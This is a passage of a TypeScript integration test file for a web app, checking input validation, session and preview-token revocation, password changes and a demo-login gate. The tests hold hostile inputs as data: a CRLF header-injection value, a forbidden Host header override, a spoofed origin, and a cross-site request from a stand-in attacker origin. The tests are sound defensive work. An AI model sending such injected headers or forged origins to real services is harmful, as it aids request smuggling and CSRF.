    const delDup = await apiJson(`/api/projects/${dupProjectId}`, { method: 'DELETE', token });
    assert.equal(delDup.status, 200);

    const impAfterDelete = await apiJson('/api/projects/import-zip', {
      method: 'POST',
      token,
      body: { name: 'Reclaimed Quota Project', type: 'web', zipBase64: zip2B64 },
    });
    assert.equal(impAfterDelete.status, 201);
  } finally {
    if (prevStorageLimit === undefined) delete process.env.CARMEN_MAX_USER_STORAGE_BYTES;
    else process.env.CARMEN_MAX_USER_STORAGE_BYTES = prevStorageLimit;
  }
});

test('Group 2 regression: auth register preserves locale/theme, skills/projects reject type confusion & array bodies, and resolveServerListenOptions clamps PORT > 65535', async () => {
  resetRateLimitsForTest();
  const { resolveServerListenOptions } = await import('../server');
  assert.equal(resolveServerListenOptions([], { PORT: '99999' }).port, 3000);
  assert.equal(resolveServerListenOptions([], { PORT: '8080' }).port, 8080);

  const badLocale = await apiJson('/api/auth/register', {
    method: 'POST',
    body: {
      email: `reg-bad-loc-${Date.now()}@carmen.test`,
      password: 'Password123!',
      name: 'Bad Locale',
      locale: 'fr',
    },
  });
  assert.equal(badLocale.status, 400);

  const goodReg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: {
      email: `reg-en-light-${Date.now()}@carmen.test`,
      password: 'Password123!',
      name: 'English Light User',
      locale: 'en',
      theme: 'light',
    },
  });
  assert.equal(goodReg.status, 201);
  const regUser = goodReg.json.user as { locale: string; theme: string };
  assert.equal(regUser.locale, 'en');
  assert.equal(regUser.theme, 'light');
  const token = goodReg.cookieToken;

  // JSON array body should be normalized to {} -> 400 validation error (never 500 TypeError)
  const arrBody = await apiJson('/api/skills', {
    method: 'POST',
    token,
    body: [],
  });
  assert.equal(arrBody.status, 400);

  const badDesc = await apiJson('/api/skills', {
    method: 'POST',
    token,
    body: { name: 'bad-type-skill', category: 'development', description: 123 },
  });
  assert.equal(badDesc.status, 400);

  const badPurpose = await apiJson('/api/skills', {
    method: 'POST',
    token,
    body: { name: 'bad-purpose-skill', category: 'development', description: 'Valid long description here.', purpose: {} },
  });
  assert.equal(badPurpose.status, 400);

  const created = await apiJson('/api/skills', {
    method: 'POST',
    token,
    body: {
      name: `reg-skill-${Date.now()}`,
      category: 'development',
      description: 'Valid skill package description for Group 2 integration regression testing.',
    },
  });
  assert.equal(created.status, 201);
  const skillId = String((created.json.skill as { id: string }).id);

  const badToggle = await apiJson(`/api/skills/${skillId}/toggle`, {
    method: 'POST',
    token,
    body: {},
  });
  assert.equal(badToggle.status, 400);

  const badApprove = await apiJson(`/api/skills/${skillId}/approve`, {
    method: 'POST',
    token,
    body: { permissions: 'READ' },
  });
  assert.equal(badApprove.status, 400);
});

test('Group 5 regression: /api/projects/:id/chat rejects forbidden or CRLF localProviderConfig.extraHeaders with HTTP 400', async () => {
  resetRateLimitsForTest();
  const reg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: {
      email: `local-headers-${Date.now()}@carmen.test`,
      password: 'Password123!',
      name: 'Local Headers Tester',
    },
  });
  assert.equal(reg.status, 201);
  const token = reg.cookieToken;

  const projRes = await apiJson('/api/projects', {
    method: 'POST',
    token,
    body: { name: 'Local Extra Headers Validation App', type: 'web' },
  });
  assert.equal(projRes.status, 201);
  const projectId = String((projRes.json.project as { id: string }).id);

  const forbiddenHeader = await apiJson(`/api/projects/${projectId}/chat`, {
    method: 'POST',
    token,
    body: {
      prompt: 'Check forbidden header',
      mode: 'discuss',
      modelId: 'gpt-4o-mini',
      localProviderConfig: {
        provider: 'openai',
        label: 'Local',
        apiKey: 'sk-local-header-test',
        tierDeclared: 'paid',
        extraHeaders: { Host: 'internal.local' },
      },
    },
  });
  assert.equal(forbiddenHeader.status, 400);

  const crlfHeader = await apiJson(`/api/projects/${projectId}/chat`, {
    method: 'POST',
    token,
    body: {
      prompt: 'Check CRLF header',
      mode: 'discuss',
      modelId: 'gpt-4o-mini',
      localProviderConfig: {
        provider: 'openai',
        label: 'Local',
        apiKey: 'sk-local-header-test',
        tierDeclared: 'paid',
        extraHeaders: { 'X-Org-Id': 'bad\r\nheader' },
      },
    },
  });
  assert.equal(crlfHeader.status, 400);
});

test('Batch 3 Security: change-password, logout-all + preview token revocation, demo gate, demo CSRF, preview Origin mismatch & Permissions-Policy', async () => {
  resetRateLimitsForTest();

  // 1) Permissions-Policy header present on API responses
  const healthRes = await fetch(`${baseUrl}/api/health`);
  assert.equal(healthRes.status, 200);
  assert.equal(healthRes.headers.get('permissions-policy'), 'camera=(), microphone=(), geolocation=()');

  // 2) Register user + create second session + create project + mint preview token
  const email = 'batch3-auth-sec@example.com';
  const reg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email, password: 'InitialPassword123!', name: 'Batch3 User' },
  });
  assert.equal(reg.status, 201);
  const session1 = reg.cookieToken;

  const login2 = await apiJson('/api/auth/login', {
    method: 'POST',
    body: { email, password: 'InitialPassword123!' },
  });
  assert.equal(login2.status, 200);
  const session2 = login2.cookieToken;

  const projRes = await apiJson('/api/projects', {
    method: 'POST',
    token: session1,
    body: { name: 'Batch3 Preview Revocation', type: 'web' },
  });
  assert.equal(projRes.status, 201);
  const projectId = String((projRes.json.project as { id: string }).id);

  const tokRes = await apiJson(`/api/projects/${projectId}/preview-token`, { token: session1 });
  assert.equal(tokRes.status, 200);
  const oldPreviewToken = String(tokRes.json.token);

  // Verify Origin mismatch with X-Carmen-Preview-Parent-Origin is rejected even when Sec-Fetch-Site is same-origin
  const spoofedParent = 'https://spoofed-parent.example.net';
  const mismatchRes = await fetch(`${baseUrl}/preview/${projectId}/`, {
    headers: {
      'X-Carmen-Preview-Token': oldPreviewToken,
      'X-Carmen-Preview-Parent-Origin': spoofedParent,
      Origin: 'https://actual-origin.example.com',
      'Sec-Fetch-Site': 'same-origin',
    },
  });
  assert.equal(mismatchRes.status, 200);
  const mismatchHtml = await mismatchRes.text();
  assert.equal(mismatchHtml.includes(spoofedParent), false, 'Mismatched Origin must prevent trusting X-Carmen-Preview-Parent-Origin');

  // 3) change-password rejects wrong current password & identical password, succeeds with valid new password
  const badCur = await apiJson('/api/auth/change-password', {
    method: 'POST',
    token: session1,
    body: { currentPassword: 'WrongPassword!', newPassword: 'NewPassword456!' },
  });
  assert.equal(badCur.status, 403);

  const samePw = await apiJson('/api/auth/change-password', {
    method: 'POST',
    token: session1,
    body: { currentPassword: 'InitialPassword123!', newPassword: 'InitialPassword123!' },
  });
  assert.equal(samePw.status, 400);

  // Wait 1.1s so sessions_revoked_at (epoch seconds) advances strictly past old token iat
  await new Promise((r) => setTimeout(r, 1100));

  const chgOk = await apiJson('/api/auth/change-password', {
    method: 'POST',
    token: session1,
    body: { currentPassword: 'InitialPassword123!', newPassword: 'NewPassword456!' },
  });
  assert.equal(chgOk.status, 200);
  const freshSession = chgOk.cookieToken;
  assert.ok(freshSession && freshSession !== session1, 'change-password must rotate session cookie');

  // Old sessions & pre-rotation preview token must now be invalid/revoked
  const oldS1Me = await apiJson('/api/auth/me', { token: session1 });
  assert.equal(oldS1Me.status, 401);
  const oldS2Me = await apiJson('/api/auth/me', { token: session2 });
  assert.equal(oldS2Me.status, 401);

  const revokedPreview = await fetch(`${baseUrl}/preview/${projectId}/`, {
    headers: { 'X-Carmen-Preview-Token': oldPreviewToken },
  });
  assert.equal(revokedPreview.status, 403);

  // Fresh session works and new preview token works
  const freshMe = await apiJson('/api/auth/me', { token: freshSession });
  assert.equal(freshMe.status, 200);

  const freshTokRes = await apiJson(`/api/projects/${projectId}/preview-token`, { token: freshSession });
  assert.equal(freshTokRes.status, 200);
  const freshPreviewToken = String(freshTokRes.json.token);
  const freshPreview = await fetch(`${baseUrl}/preview/${projectId}/`, {
    headers: { 'X-Carmen-Preview-Token': freshPreviewToken },
  });
  assert.equal(freshPreview.status, 200);

  // 4) logout-all revokes current session + minted preview tokens
  await new Promise((r) => setTimeout(r, 1100));
  const logoutAllRes = await apiJson('/api/auth/logout-all', {
    method: 'POST',
    token: freshSession,
  });
  assert.equal(logoutAllRes.status, 200);

  const afterLogoutAllMe = await apiJson('/api/auth/me', { token: freshSession });
  assert.equal(afterLogoutAllMe.status, 401);
  const afterLogoutAllPreview = await fetch(`${baseUrl}/preview/${projectId}/`, {
    headers: { 'X-Carmen-Preview-Token': freshPreviewToken },
  });
  assert.equal(afterLogoutAllPreview.status, 403);

  // 5) Demo login disabled gate blocks BOTH /api/auth/demo AND password login to demo@carmen.dev
  const prevDemoEnv = process.env.CARMEN_ENABLE_DEMO;
  try {
    process.env.CARMEN_ENABLE_DEMO = '1';
    const crossSiteDemo = await fetch(`${baseUrl}/api/auth/demo`, {
      method: 'POST',
      headers: {
        Origin: 'https://evil-attacker.example.net',
        'Sec-Fetch-Site': 'cross-site',
      },
    });
    assert.equal(crossSiteDemo.status, 403);

    // Seed usr_demo_carmen via legitimate demo login, then disable demo mode
    const seedDemo = await apiJson('/api/auth/demo', { method: 'POST' });
    assert.equal(seedDemo.status, 200);

    process.env.CARMEN_ENABLE_DEMO = '0';
    const demoPwAttempt = await apiJson('/api/auth/login', {
      method: 'POST',
      body: { email: 'dev@carmen.app', password: 'any-password-123' },
    });
    assert.equal(demoPwAttempt.status, 403);
    assert.equal(demoPwAttempt.json.code, 'DEMO_LOGIN_DISABLED');
  } finally {
    if (prevDemoEnv === undefined) delete process.env.CARMEN_ENABLE_DEMO;
    else process.env.CARMEN_ENABLE_DEMO = prevDemoEnv;
  }
});






